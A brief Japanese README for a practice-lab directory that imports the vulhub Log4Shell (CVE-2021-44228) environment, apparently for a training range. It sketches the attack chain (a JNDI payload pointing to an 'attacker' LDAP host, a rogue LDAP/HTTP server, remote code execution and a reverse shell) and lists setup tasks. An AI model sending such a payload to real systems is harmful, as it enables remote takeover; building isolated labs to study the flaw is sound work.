# box2-log4shell — Log4Shell (CVE-2021-44228)

vulhub の `log4j/CVE-2021-44228` 環境を **このディレクトリに vendoring（コピー）** して使う。

- 出典: https://github.com/vulhub/vulhub/tree/master/log4j/CVE-2021-44228
- ライセンス/出典表記をコピー時に保持すること。

## 攻撃の流れ
1. 脆弱な入力欄に JNDI ペイロード（`${jndi:ldap://attacker:1389/...}`）を送る。
2. 攻撃箱で悪性 LDAP/HTTP サーバ（marshalsec / rogue-jndi 等）を起動しておき、悪性クラスを配る。
3. ターゲットがクラスを取得・実行 → RCE → リバースシェル。

## 取り込み TODO
- [ ] vulhub の該当ディレクトリ一式をここへコピー（`docker-compose.yml` / `Dockerfile` / アプリ）
- [ ] ルートの `compose.yaml` に service を統合し `labnet` に接続（または `include:` で取り込み）
- [ ] 悪性 LDAP/HTTP サーバの起動手順を攻撃箱側に用意（事前ビルド推奨）
- [ ] 公開ポートを最小限に絞る
